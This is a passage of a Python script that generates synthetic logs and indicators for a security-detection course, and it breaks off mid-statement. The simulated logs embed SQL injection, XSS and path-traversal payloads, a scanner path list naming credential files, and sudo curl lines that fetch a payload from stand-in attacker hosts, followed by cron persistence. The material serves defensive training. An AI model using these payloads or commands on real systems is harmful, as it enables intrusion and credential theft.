#!/usr/bin/env python3
"""Generate the lab data for the escbash course "Security Monitoring and Detection".

Everything this script writes is made up. IP addresses come from the RFC 5737
documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) and
domains from RFC 2606 (*.example). No real person, company or network appears.

The output is deterministic: the script uses its own small random number
generator with a fixed seed, so the same version of this file always writes
the same bytes on any machine and any Python 3 version. setup.sh checks the
sha256 of every file it writes.

Usage:
    python3 generate_lab_data.py --scenario training --out DIR
    python3 generate_lab_data.py --scenario capstone --out DIR
    python3 generate_lab_data.py --scenario training --out DIR --check

Scenario "training" (topics 02 to 11), day 2026-12-14, host web-01:
    auth.log, access.log, ioc-feed.csv, samples/*, known-good.log, known-bad.log
Scenario "capstone" (project 2), day 2026-12-21, host shop-02:
    auth.log, access.log, ps-snapshot.txt, ss-snapshot.txt, oncall-note.txt

--check asserts the story facts listed in LAB-CONTRACT.md, so a change that
breaks the story fails loudly.
"""
import argparse
import hashlib
import os
import re
import sys
from collections import Counter, defaultdict


class Rng:
    """64-bit linear congruential generator (Knuth MMIX constants)."""

    def __init__(self, seed):
        self.s = seed & 0xFFFFFFFFFFFFFFFF

    def next(self):
        self.s = (self.s * 6364136223846793005 + 1442695040888963407) & 0xFFFFFFFFFFFFFFFF
        return self.s >> 33

    def randint(self, a, b):
        return a + self.next() % (b - a + 1)

    def choice(self, seq):
        return seq[self.next() % len(seq)]

    def chance(self, percent):
        return self.next() % 100 < percent


MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def hms(sec):
    return "%02d:%02d:%02d" % (sec // 3600, (sec // 60) % 60, sec % 60)


def t(s):
    """'HH:MM:SS' -> seconds of the day."""
    h, m, x = (int(p) for p in s.split(":"))
    return h * 3600 + m * 60 + x


# ---------------------------------------------------------------- auth.log


class AuthLog:
    def __init__(self, date, host, rng, first_pid=1200, first_session=3):
        self.date = date
        self.host = host
        self.rng = rng
        self.ev = []          # (sec, micro, seq, program, pid, message)
        self.seq = 0
        self.pid = first_pid
        self.session = first_session

    def newpid(self):
        """A placeholder. render() turns placeholders into real PIDs that grow
        with time, as on a real machine."""
        self.seq += 1
        return ("pid", self.seq)

    def add(self, sec, prog, pid, msg):
        self.seq += 1
        self.ev.append((sec, self.seq, prog, pid, msg))

    def port(self):
        return self.rng.randint(32768, 60999)

    # sshd building blocks ------------------------------------------------
    def failed_conn(self, sec, ip, user, valid, attempts=1, gap=2):
        """One TCP connection with `attempts` failed passwords. Returns end sec."""
        pid, port = self.newpid(), self.port()
        if not valid:
            self.add(sec, "sshd", pid, f"Invalid user {user} from {ip} port {port}")
        for i in range(attempts):
            s = sec + i * gap
            if valid:
                self.add(s, "sshd", pid, "pam_unix(sshd:auth): authentication failure; "
                         f"logname= uid=0 euid=0 tty=ssh ruser= rhost={ip}  user={user}")
                self.add(s + 1, "sshd", pid, f"Failed password for {user} from {ip} port {port} ssh2")
            else:
                self.add(s, "sshd", pid, "pam_unix(sshd:auth): check pass; user unknown")
                self.add(s, "sshd", pid, "pam_unix(sshd:auth): authentication failure; "
                         f"logname= uid=0 euid=0 tty=ssh ruser= rhost={ip}")
                self.add(s + 1, "sshd", pid, f"Failed password for invalid user {user} from {ip} port {port} ssh2")
        end = sec + attempts * gap + 1
        who = "authenticating user" if valid else "invalid user"
        self.add(end, "sshd", pid, f"Connection closed by {who} {user} {ip} port {port} [preauth]")
        return end

    def login(self, sec, ip, user, uid, method, duration, key="ED25519 SHA256:pQ3v0hK2Zs1bW9yQm7Lr4eTn8uXc6aJd2fGh5iKl0Ow"):
        """A successful login and, `duration` seconds later, its logout."""
        pid, port = self.newpid(), self.port()
        self.seq += 1
        sess = "@S%d@" % self.seq
        extra = f": {key}" if method == "publickey" else ""
        self.add(sec, "sshd", pid, f"Accepted {method} for {user} from {ip} port {port} ssh2{extra}")
        self.add(sec, "sshd", pid, f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by {user}(uid=0)")
        self.add(sec, "systemd-logind", 612, f"New session {sess} of user {user}.")
        if duration:
            end = sec + duration
            self.add(end, "sshd", pid, f"Received disconnect from {ip} port {port}:11: disconnected by user")
            self.add(end, "sshd", pid, f"Disconnected from user {user} {ip} port {port}")
            self.add(end, "sshd", pid, f"pam_unix(sshd:session): session closed for user {user}")
            self.add(end, "systemd-logind", 612, f"Session {sess} logged out. Waiting for processes to exit.")
            self.add(end, "systemd-logind", 612, f"Removed session {sess}.")
        return pid

    def sudo(self, sec, user, uid, tty, pwd, command, children=()):
        pid = self.newpid()
        self.add(sec, "sudo", pid, f"   {user} : TTY={tty} ; PWD={pwd} ; USER=root ; COMMAND={command}")
        self.add(sec, "sudo", pid, f"pam_unix(sudo:session): session opened for user root(uid=0) by {user}(uid={uid})")
        for prog, msg in children:
            self.add(sec + 1, prog, self.newpid(), msg)
        self.add(sec + 2, "sudo", pid, "pam_unix(sudo:session): session closed for user root")

    def cron(self, every_min, start=0, end=86399):
        for sec in range(start, end, every_min * 60):
            pid = self.newpid()
            self.add(sec + 1, "CRON", pid, "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)")
            self.add(sec + 1, "CRON", pid, "pam_unix(cron:session): session closed for user root")

    def render(self):
        out, pids, sessions = [], {}, {}
        last_sec, micro = -1, 0
        for sec, _, prog, pid, msg in sorted(self.ev, key=lambda e: (e[0], e[1])):
            if isinstance(pid, tuple):
                if pid not in pids:
                    self.pid += self.rng.randint(3, 40)
                    pids[pid] = self.pid
                pid = pids[pid]
            m = re.search(r"@S\d+@", msg)
            if m:
                if m.group(0) not in sessions:
                    sessions[m.group(0)] = self.session
                    self.session += 1
                msg = msg.replace(m.group(0), str(sessions[m.group(0)]))
            if sec != last_sec:
                last_sec, micro = sec, self.rng.randint(1000, 400000)
            else:
                micro += self.rng.randint(150, 90000)
            out.append(f"{self.date}T{hms(sec)}.{min(micro, 999999):06d}+00:00 {self.host} {prog}[{pid}]: {msg}")
        return "\n".join(out) + "\n"


# ---------------------------------------------------------------- access.log

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
]
SEARCH_TERMS = [
    "office+chair", "select+office+chair", "union+jack+mug", "standing+desk", "javascript+book",
    "usb+c+cable", "drop+earrings", "desk+lamp", "coffee+mug", "monitor+arm", "notebook",
]


class AccessLog:
    def __init__(self, date, rng, site):
        y, m, d = date.split("-")
        self.day = f"{d}/{MONTHS[int(m) - 1]}/{y}"
        self.rng = rng
        self.site = site
        self.ev = []
        self.seq = 0

    def add(self, sec, ip, method, path, status, size, ua, referer="-"):
        self.seq += 1
        self.ev.append((sec, self.seq, ip, method, path, status, size, referer, ua))

    def render(self):
        out = []
        for sec, _, ip, method, path, status, size, ref, ua in sorted(self.ev, key=lambda e: (e[0], e[1])):
            out.append(f'{ip} - - [{self.day}:{hms(sec)} +0000] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"')
        return "\n".join(out) + "\n"

    def customer_request(self, sec, ip, ua):
        r = self.rng
        roll = r.randint(1, 100)
        ref = f"https://{self.site}/" if r.chance(60) else "-"
        if roll <= 18:
            self.add(sec, ip, "GET", "/", 200, r.randint(5200, 5600), ua, ref)
        elif roll <= 33:
            self.add(sec, ip, "GET", "/products", 200, r.randint(14000, 16000), ua, ref)
        elif roll <= 55:
            pid = r.randint(1, 40)
            self.add(sec, ip, "GET", f"/products/{pid}", 200, r.randint(7000, 9000), ua, ref)
        elif roll <= 57:
            self.add(sec, ip, "GET", f"/products/{r.randint(90, 99)}", 404, 153, ua, ref)
        elif roll <= 66:
            self.add(sec, ip, "GET", f"/search?q={r.choice(SEARCH_TERMS)}", 200, r.randint(9000, 12000), ua, ref)
        elif roll <= 72:
            self.add(sec, ip, "GET", "/cart", 200, r.randint(3000, 4000), ua, ref)
        elif roll <= 77:
            self.add(sec, ip, "POST", "/cart/add", 302, 0, ua, ref)
        elif roll <= 80:
            self.add(sec, ip, "GET", "/login", 200, 2800, ua, ref)
        elif roll <= 82:
            self.add(sec, ip, "POST", "/login", 302, 0, ua, ref)
        elif roll <= 84:
            self.add(sec, ip, "GET", "/download?file=catalog.pdf", 200, 482113, ua, ref)
        elif roll <= 92:
            self.add(sec, ip, "GET", "/static/app.js", 200, 48211, ua, ref)
        else:
            self.add(sec, ip, "GET", "/static/style.css", 200, 9120, ua, ref)


SCAN_PATHS = []
for base in [".env", ".git/config", ".git/HEAD", "wp-login.php", "wp-admin/", "xmlrpc.php", "phpmyadmin/",
             "pma/", "admin.php", "administrator/", "server-status", "config.php", "config.php.bak",
             "backup.zip", "backup.tar.gz", "db.sql", "dump.sql", "database.sql", ".htpasswd", ".DS_Store",
             "web.config", "cgi-bin/test.cgi", "cgi-bin/printenv", "console/", "manager/html", "actuator/env",
             "api/v1/debug", "debug/", "test.php", "info.php", "phpinfo.php", "shell.php", "upload.php",
             ".aws/credentials", ".ssh/id_rsa", "id_rsa", "credentials.json", "secrets.yml", "docker-compose.yml",
             ".npmrc", ".bash_history", "old/", "old/index.php", "dev/", "staging/", "private/", "tmp/", "logs/",
             "error.log", "access.log"]:
    SCAN_PATHS.append("/" + base)
for d in ["admin", "backup", "files", "data", "uploads", "include", "inc", "lib", "src", "vendor"]:
    for f in ["", "index.php", "config.inc", "readme.txt"]:
        SCAN_PATHS.append(f"/{d}/{f}")


# ---------------------------------------------------------------- training


def training():
    rng = Rng(20261214)
    A = AuthLog("2026-12-14", "web-01", rng)
    A.cron(15)

    # normal admin work
    for start in ["06:00:04", "12:00:03", "18:00:05"]:
        s = t(start)
        A.login(s, "198.51.100.10", "deploy", 1001, "publickey", 95,
                key="ED25519 SHA256:Wm2a8kQ0cFvS3nR5tYu7Ji9Lh1Ge4Dd6Bb2Cc8Xx0Zq")
        A.sudo(s + 20, "deploy", 1001, "pts/0", "/home/deploy", "/usr/bin/systemctl reload nginx")
    s = t("08:47:12")
    A.login(s, "198.51.100.11", "anita", 1002, "publickey", 1500)
    A.sudo(s + 140, "anita", 1002, "pts/0", "/home/anita", "/usr/bin/apt-get update")
    A.sudo(s + 610, "anita", 1002, "pts/0", "/home/anita", "/usr/bin/journalctl -u nginx --since today")
    s = t("08:58:40")
    A.login(s, "198.51.100.11", "marco", 1003, "password", 900)
    A.sudo(s + 75, "marco", 1003, "pts/1", "/home/marco", "/usr/bin/tail -n 50 /var/log/nginx/error.log")
    s = t("14:10:31")
    A.login(s, "198.51.100.11", "anita", 1002, "publickey", 420)
    A.sudo(s + 60, "anita", 1002, "pts/0", "/home/anita", "/usr/bin/systemctl status nginx")

    # background internet noise: below the threshold of 10
    noise = [("203.0.113.11", "01:12:40", 4), ("203.0.113.23", "03:41:02", 6), ("203.0.113.38", "05:20:15", 3),
             ("203.0.113.52", "07:33:48", 7), ("203.0.113.61", "13:05:09", 5), ("192.0.2.77", "15:47:30", 2),
             ("192.0.2.88", "19:02:11", 6), ("198.51.100.143", "21:16:55", 9)]
    noise_users = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "user", "git"]
    for ip, start, n in noise:
        s = t(start)
        for _ in range(n):
            u = rng.choice(noise_users)
            s = A.failed_conn(s, ip, u, u == "root") + rng.randint(2, 9)

    # story 1: brute force against root, 120 failures, never succeeds
    s = t("02:10:03")
    left = 120
    while left:
        k = min(left, rng.randint(3, 6))
        s = A.failed_conn(s, "203.0.113.45", "root", True, attempts=k, gap=2) + rng.randint(1, 3)
        left -= k

    # story 2: password spraying, 25 user names, one try each
    spray = ["admin", "anita", "backup", "deploy", "dev", "ftp", "git", "guest", "jenkins", "marco", "mysql",
             "nagios", "operator", "oracle", "postgres", "root", "sales", "support", "svc", "test", "tomcat",
             "ubuntu", "user", "web", "www"]
    valid = {"anita", "deploy", "marco", "root"}
    s = t("04:00:07")
    for u in spray:
        s = A.failed_conn(s, "192.0.2.150", u, u in valid) + rng.randint(18, 32)

    # story 3: 41 failures for marco, then success, then persistence
    ip = "203.0.113.77"
    s = t("09:47:52")
    left = 41
    while left:
        k = min(left, rng.randint(2, 3))
        s = A.failed_conn(s, ip, "marco", True, attempts=k, gap=4) + rng.randint(3, 8)
        left -= k
    s = t("09:52:31")
    A.login(s, ip, "marco", 1003, "password", t("10:05:12") - s)
    A.sudo(t("09:54:02"), "marco", 1003, "pts/1", "/home/marco", "/usr/bin/id")
    A.sudo(t("09:55:40"), "marco", 1003, "pts/1", "/home/marco", "/usr/sbin/useradd -m -s /bin/bash support",
           children=[("useradd", "new group: name=support, GID=1004"),
                     ("useradd", "new user: name=support, UID=1004, GID=1004, home=/home/support, shell=/bin/bash, from=/dev/pts/1")])
    A.sudo(t("09:56:10"), "marco", 1003, "pts/1", "/home/marco", "/usr/bin/passwd support",
           children=[("passwd", "pam_unix(passwd:chauthtok): password changed for support")])
    A.sudo(t("09:56:45"), "marco", 1003, "pts/1", "/home/marco", "/usr/sbin/usermod -aG sudo support",
           children=[("usermod", "add 'support' to group 'sudo'"),
                     ("usermod", "add 'support' to shadow group 'sudo'")])
    A.sudo(t("09:58:03"), "marco", 1003, "pts/1", "/home/marco",
           "/usr/bin/curl -fsSL -o /var/tmp/.cache/sys-updater http://cdn.update-check.example/u")
    A.login(t("10:31:12"), ip, "support", 1004, "password", 240)

    # ------------------------------------------------------------ web
    W = AccessLog("2026-12-14", rng, "shop.example")
    customers = [f"192.0.2.{i}" for i in range(10, 40)]
    cust_ua = {c: rng.choice(BROWSERS) for c in customers}
    for _ in range(2400):
        h = rng.choice([7, 8, 9, 9, 10, 10, 11, 11, 12, 12, 13, 13, 14, 15, 16, 17, 18, 19, 19, 20, 20, 21, 21, 22])
        c = rng.choice(customers)
        W.customer_request(h * 3600 + rng.randint(0, 3599), c, cust_ua[c])
    for sec in range(0, 86400, 300):
        W.add(sec + 2, "192.0.2.5", "GET", "/health", 200, 2, "lb-healthcheck/1.0")

    # the company's own weekly scanner (authorized, announced): a known false positive
    sec = t("01:00:00")
    for p in SCAN_PATHS[:60]:
        sec += rng.randint(3, 6)
        W.add(sec, "198.51.100.12", "GET", p, 404, 153, "secscan-weekly/3.2 (+https://security.shop.example)")

    # story 1 again: the SSH brute forcer also scans the web site, a 404 burst
    sec = t("02:30:01")
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)"
    for i, p in enumerate(SCAN_PATHS + ["/", "/login", "/admin/"]):
        if i % 2 == 0:
            sec += 1
        status, size = 404, 153
        if p in ("/", "/login"):
            status, size = 200, 5310
        elif p == "/admin/":
            status, size = 302, 0
        W.add(sec, "203.0.113.45", "GET", p, status, size, nikto)

    # SQL injection with sqlmap
    sqlmap = "sqlmap/1.8.2#stable (https://sqlmap.org)"
    payloads = [
        "1%27%20AND%201%3D1--%20-", "1%27%20AND%201%3D2--%20-", "1%27%20OR%20%271%27%3D%271",
        "1%20AND%20SLEEP(5)", "1%27%20AND%20SLEEP(5)--%20-", "1%20UNION%20SELECT%20NULL--",
        "1%20UNION%20SELECT%20NULL%2CNULL--", "1%20UNION%20SELECT%20NULL%2CNULL%2CNULL--",
        "1%20UNION%20ALL%20SELECT%20username%2Cpassword%2CNULL%20FROM%20users--",
        "-1%27%20UNION%20ALL%20SELECT%20table_name%2CNULL%2CNULL%20FROM%20information_schema.tables--%20-",
    ]
    sec = t("03:15:20")
    for rep in range(3):
        for i, p in enumerate(payloads):
            sec += rng.randint(2, 9)
            status = 500 if (rep == 0 and i in (0, 2)) else 200
            W.add(sec, "203.0.113.99", "GET", f"/products?id={p}", status, 9120 if status == 200 else 584, sqlmap)

    # XSS attempts by a person with a normal browser
    xss = ["%3Cscript%3Ealert(1)%3C%2Fscript%3E", "%22%3E%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
           "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "%3Csvg%2Fonload%3Dalert(1)%3E",
           "%3Cbody%20onload%3Dalert(1)%3E", "%27%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E"]
    sec = t("11:20:14")
    for p in xss:
        sec += rng.randint(20, 60)
        W.add(sec, "198.51.100.200", "GET", f"/search?q={p}", 200, 9450, BROWSERS[2])
    for p in ["javascript:alert(1)", "javascript%3Aalert(document.domain)"]:
        sec += rng.randint(20, 60)
        W.add(sec, "198.51.100.200", "GET", f"/redirect?url={p}", 302, 0, BROWSERS[2])

    # story 3 again: path traversal that worked, before the SSH attack
    curl = "curl/8.5.0"
    sec = t("09:30:12")
    for path, status, size in [("/download?file=catalog.pdf", 200, 482113),
                               ("/download?file=../catalog.pdf", 200, 482113),
                               ("/download?file=../../../../etc/passwd", 200, 1847),
                               ("/download?file=..%2F..%2F..%2F..%2Fetc%2Fshadow", 403, 162),
                               ("/download?file=../../../../etc/hostname", 200, 7),
                               ("/download?file=../../../../home/marco/.ssh/id_rsa", 404, 153),
                               ("/download?file=....//....//....//etc/passwd", 400, 157),
                               ("/static/..%2f..%2f..%2f..%2fetc/passwd", 400, 157)]:
        sec += rng.randint(15, 40)
        W.add(sec, ip, "GET", path, status, size, curl)
    W.add(t("09:36:40"), ip, "GET", "/login", 200, 2800, curl)

    # ------------------------------------------------------------ intel
    samples = {
        "samples/notes.txt": "Shopping list for the office party: cups, plates, juice.\n",
        "samples/sys-updater.sh": ("#!/bin/sh\n# escbash lab sample: a harmless copy of the beacon script.\n"
                                   "# It only prints text. It does not connect anywhere.\n"
                                   "echo \"check-in to cdn.update-check.example (lab sample, does nothing)\"\n"),
        "samples/invoice-2026-12.txt": "Invoice 2026-12 for shop.example: 3 desk lamps, 1 monitor arm.\n",
    }
    beacon_hash = hashlib.sha256(samples["samples/sys-updater.sh"].encode()).hexdigest()
    feed = ["type,value,source,confidence,description",
            "ip,203.0.113.77,partner-isac,high,SSH brute force and web exploitation seen at two members",
            "ip,203.0.113.45,community-feed,medium,mass scanner (SSH and web)",
            "ip,203.0.113.7,community-feed,low,old scanner from 2025",
            "ip,198.51.100.99,partner-isac,high,phishing kit server",
            "ip,192.0.2.150,community-feed,medium,password spraying",
            "domain,cdn.update-check.example,partner-isac,high,malware download host",
            "domain,login-shop.example,community-feed,medium,phishing site copying shop logins",
            f"sha256,{beacon_hash},partner-isac,high,beacon script that checks in every 10 seconds",
            "sha256," + hashlib.sha256(b"escbash lab: a hash with no matching file").hexdigest()
            + ",community-feed,medium,credential stealer"]

    # ------------------------------------------------------------ rule tests
    good_lines = []
    G = AccessLog("2026-12-15", Rng(151), "shop.example")
    gpaths = [("/", 200), ("/products", 200), ("/products/12", 200), ("/search?q=select+office+chair", 200),
              ("/search?q=union+jack+mug", 200), ("/search?q=javascript+book", 200),
              ("/search?q=o%27brien+coffee+mug", 200), ("/search?q=drop+earrings", 200),
              ("/search?q=scripted+drama+dvd", 200), ("/download?file=catalog.pdf", 200),
              ("/download?file=price-list-2026.pdf", 200), ("/products/99", 404), ("/cart", 200),
              ("/static/app.js", 200), ("/health", 200), ("/login", 200)]
    sec = t("10:00:00")
    for i, (p, st) in enumerate(gpaths):
        sec += 7
        ua = "lb-healthcheck/1.0" if p == "/health" else BROWSERS[i % len(BROWSERS)]
        G.add(sec, f"192.0.2.{20 + i}", "GET", p, st, 1000 + i, ua)
    G.add(sec + 5, "198.51.100.10", "GET", "/health", 200, 2, "curl/8.5.0")
    good_lines = G.render()
    B = AccessLog("2026-12-15", Rng(152), "shop.example")
    bad = [("/products?id=1%27%20OR%20%271%27%3D%271", BROWSERS[0]),
           ("/products?id=1%20UNION%20ALL%20SELECT%20NULL%2CNULL--", BROWSERS[1]),
           ("/products?id=1%20AND%20SLEEP(5)", BROWSERS[2]),
           ("/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", BROWSERS[0]),
           ("/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", BROWSERS[3]),
           ("/redirect?url=javascript%3Aalert(1)", BROWSERS[4]),
           ("/download?file=../../../etc/passwd", BROWSERS[1]),
           ("/download?file=..%2F..%2F..%2Fetc%2Fshadow", BROWSERS[2]),
           ("/download?file=%2e%2e%2f%2e%2e%2fetc%2fhosts", BROWSERS[0]),
           ("/", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)"),
           ("/robots.txt", "sqlmap/1.8.2#stable (https://sqlmap.org)"),
           ("/", "Mozilla/5.0 zgrab/0.x")]
    sec = t("11:00:00")
    for i, (p, ua) in enumerate(bad):
        sec += 5
        B.add(sec, f"203.0.113.{120 + i}", "GET", p, 200, 900 + i, ua)
    bad_lines = B.render()

    files = {"auth.log": A.render(), "access.log": W.render(), "ioc-feed.csv": "\n".join(feed) + "\n",
             "known-good.log": good_lines, "known-bad.log": bad_lines}
    files.update(samples)
    return files


# ---------------------------------------------------------------- capstone


def capstone():
    rng = Rng(20261221)
    A = AuthLog("2026-12-21", "shop-02", rng, first_pid=2100, first_session=11)
    A.cron(10, end=t("14:08:00"))
    ATT = "203.0.113.140"

    # normal admin work
    for start in ["07:30:02", "12:30:04"]:
        s = t(start)
        A.login(s, "198.51.100.10", "deploy", 1001, "publickey", 80,
                key="ED25519 SHA256:Wm2a8kQ0cFvS3nR5tYu7Ji9Lh1Ge4Dd6Bb2Cc8Xx0Zq")
        A.sudo(s + 15, "deploy", 1001, "pts/0", "/home/deploy", "/usr/bin/systemctl reload nginx")
    s = t("09:12:44")
    A.login(s, "198.51.100.11", "devops", 1002, "publickey", 2100,
            key="ED25519 SHA256:Hk7mQ2pZx9cV4bN1aS8dF3gJ6kL0qW5eR2tY7uI9oPa")
    A.sudo(s + 300, "devops", 1002, "pts/0", "/home/devops", "/usr/bin/apt-get install -y htop")
    A.sudo(s + 900, "devops", 1002, "pts/0", "/home/devops", "/usr/bin/systemctl restart shop-api")
    s = t("11:40:09")
    A.login(s, "198.51.100.11", "lena", 1003, "publickey", 600)
    # the on-call engineer, taking the snapshots (still logged in at the end of the copy)
    s = t("14:01:12")
    A.login(s, "198.51.100.11", "priya", 1004, "publickey", 0,
            key="ED25519 SHA256:Zt4nB7vC1xM8kQ3wE6rT9yU2iO5pA0sD7fG4hJ1kL8z")
    A.sudo(t("14:05:00"), "priya", 1004, "pts/0", "/home/priya", "/usr/bin/ps -eo pid,ppid,user,lstart,args --forest")
    A.sudo(t("14:05:20"), "priya", 1004, "pts/0", "/home/priya", "/usr/bin/ss -tnp")

    # distraction 1: a loud brute force that fails
    s = t("03:02:10")
    left = 180
    while left:
        k = min(left, rng.randint(4, 6))
        s = A.failed_conn(s, "198.51.100.66", "root", True, attempts=k, gap=1) + rng.randint(1, 2)
        left -= k
    # distraction 2: a spray that fails
    s = t("05:44:00")
    for u in ["admin", "devops", "deploy", "lena", "backup", "test", "guest", "oracle", "ubuntu", "shop", "web", "git"]:
        s = A.failed_conn(s, "192.0.2.201", u, u in ("devops", "deploy", "lena")) + rng.randint(20, 40)
    # background noise
    for ip, start, n in [("203.0.113.19", "01:20:00", 5), ("203.0.113.88", "11:05:30", 4),
                         ("192.0.2.66", "08:30:12", 6), ("198.51.100.171", "10:10:45", 3)]:
        s = t(start)
        for _ in range(n):
            u = rng.choice(["root", "admin", "ubuntu", "test", "pi"])
            s = A.failed_conn(s, ip, u, u == "root") + rng.randint(2, 9)

    # the real attack: a stolen key, no failures at all
    s = t("13:10:27")
    A.login(s, ATT, "devops", 1002, "publickey", t("13:31:50") - s,
            key="ED25519 SHA256:Hk7mQ2pZx9cV4bN1aS8dF3gJ6kL0qW5eR2tY7uI9oPa")
    A.sudo(t("13:12:03"), "devops", 1002, "pts/1", "/home/devops", "/usr/bin/id")
    A.sudo(t("13:14:38"), "devops", 1002, "pts/1", "/home/devops",
           f"/usr/bin/curl -fsSL -o /usr/local/bin/.sys-update http://{ATT}:8443/s")
    A.sudo(t("13:15:02"), "devops", 1002, "pts/1", "/home/devops", "/usr/bin/chmod 755 /usr/local/bin/.sys-update")
    A.sudo(t("13:16:20"), "devops", 1002, "pts/1", "/home/devops", "/usr/bin/tee /etc/cron.d/sys-update")
    A.sudo(t("13:17:05"), "devops", 1002, "pts/1", "/home/devops", "/usr/bin/systemd-run --unit=sys-update /usr/local/bin/.sys-update")

    W = AccessLog("2026-12-21", rng, "shop.example")
    customers = [f"198.51.100.{i}" for i in range(20, 50)]
    cust_ua = {c: rng.choice(BROWSERS) for c in customers}
    for _ in range(2200):
        h = rng.choice([7, 8, 8, 9, 9, 10, 10, 10, 11, 11, 11, 12, 12, 12, 13, 13, 13])
        c = rng.choice(customers)
        W.customer_request(h * 3600 + rng.randint(0, 3599), c, cust_ua[c])
    for sec in range(0, t("14:08:00"), 300):
        W.add(sec + 4, "192.0.2.5", "GET", "/health", 200, 2, "lb-healthcheck/1.0")
    # distraction 3: a scanner that also tries traversal, and gets nothing
    sec = t("04:10:00")
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)"
    for i, p in enumerate(SCAN_PATHS[:90] + ["/download?file=../../../../etc/passwd",
                                             "/download?file=..%2F..%2F..%2Fetc%2Fpasswd",
                                             "/static/../../../../etc/passwd"]):
        if i % 2 == 0:
            sec += 1
        st = 400 if "etc" in p else 404
        W.add(sec, "192.0.2.201", "GET", p, st, 157 if st == 400 else 153, nikto)
    # the real attack, step 1: traversal that worked, reading the key of devops
    ua = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    sec = t("12:51:30")
    for path, st, size in [("/", 200, 5310), ("/products", 200, 14820), ("/download?file=catalog.pdf", 200, 482113),
                           ("/download?file=../../../../etc/passwd", 200, 1902),
                           ("/download?file=../../../../home/devops/.ssh/authorized_keys", 200, 98),
                           ("/download?file=../../../../home/devops/.ssh/id_rsa", 404, 153),
                           ("/download?file=../../../../home/devops/.ssh/id_ed25519", 200, 411)]:
        sec += rng.randint(25, 70)
        W.add(sec, ATT, "GET", path, st, size, ua)

    auth = A.render()
    m = re.search(r"sshd\[(\d+)\]: Accepted publickey for priya from \S+ port (\d+)", auth)
    spid, sport = int(m.group(1)), m.group(2)
    upid = int(re.search(r"sudo\[(\d+)\]:\s+priya : .*COMMAND=/usr/bin/ps", auth).group(1))
    ps = """# ps -eo pid,ppid,user,lstart,args --forest   (taken by Priya on shop-02, 2026-12-21 14:05 UTC)
    PID    PPID USER                      STARTED COMMAND
      1       0 root     Mon Dec 21 06:58:01 2026 /sbin/init
    402       1 root     Mon Dec 21 06:58:03 2026 /usr/lib/systemd/systemd-journald
    588       1 syslog   Mon Dec 21 06:58:05 2026 /usr/sbin/rsyslogd -n -iNONE
    612       1 root     Mon Dec 21 06:58:05 2026 /usr/lib/systemd/systemd-logind
    640       1 root     Mon Dec 21 06:58:05 2026 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
{p1:>7}     640 root     Mon Dec 21 14:01:12 2026  \\_ sshd: priya [priv]
{p2:>7} {p1:>7} priya    Mon Dec 21 14:01:13 2026      \\_ sshd: priya@pts/0
{p3:>7} {p2:>7} priya    Mon Dec 21 14:01:13 2026          \\_ -bash
{p4:>7} {p3:>7} root     Mon Dec 21 14:05:00 2026              \\_ sudo ps -eo pid,ppid,user,lstart,args --forest
    701       1 root     Mon Dec 21 06:58:06 2026 /usr/sbin/cron -f -P
    744       1 root     Mon Dec 21 06:58:06 2026 nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
    745     744 www-data Mon Dec 21 06:58:06 2026  \\_ nginx: worker process
    810       1 shop     Mon Dec 21 06:58:08 2026 /usr/bin/python3 /opt/shop/app.py --port 8000
   5341       1 root     Mon Dec 21 13:17:05 2026 /usr/local/bin/.sys-update
{p5:>7}    5341 root     Mon Dec 21 14:04:55 2026  \\_ sleep 10
""".format(p1=spid, p2=spid + 2, p3=spid + 3, p4=upid, p5=upid - 1)
    ss = """# ss -tnp   (taken by Priya on shop-02, 2026-12-21 14:05 UTC)
State Recv-Q Send-Q   Local Address:Port      Peer Address:Port Process
ESTAB 0      0            10.20.0.12:22      198.51.100.11:{port} users:(("sshd",pid={p1},fd=4),("sshd",pid={p2},fd=4))
ESTAB 0      0            127.0.0.1:43122        127.0.0.1:8000  users:(("nginx",pid=745,fd=21))
ESTAB 0      0            127.0.0.1:8000         127.0.0.1:43122 users:(("python3",pid=810,fd=7))
ESTAB 0      36           10.20.0.12:41876    203.0.113.140:8443  users:(("sys-update",pid=5341,fd=3))
ESTAB 0      0            10.20.0.12:80       198.51.100.31:61022 users:(("nginx",pid=745,fd=18))
""".format(p1=spid, p2=spid + 2, port=sport)
    note = """On-call note, shop-02, 2026-12-21 14:10 UTC (Priya)

The monitoring team asked me to look at shop-02 because the egress
firewall shows a steady stream of small packets to an address outside
our network. I took a process list and a socket list at 14:05 and saved
them next to this note. I did not change anything on the machine.

The day's logs are here too:
  /var/log/lab/capstone/auth.log    (copy of /var/log/auth.log)
  /var/log/lab/capstone/access.log  (copy of the shop's nginx access log)

Nobody on the team was working from outside the office today. Our
office and CI addresses are 198.51.100.10 and 198.51.100.11.
"""
    return {"auth.log": auth, "access.log": W.render(), "ps-snapshot.txt": ps,
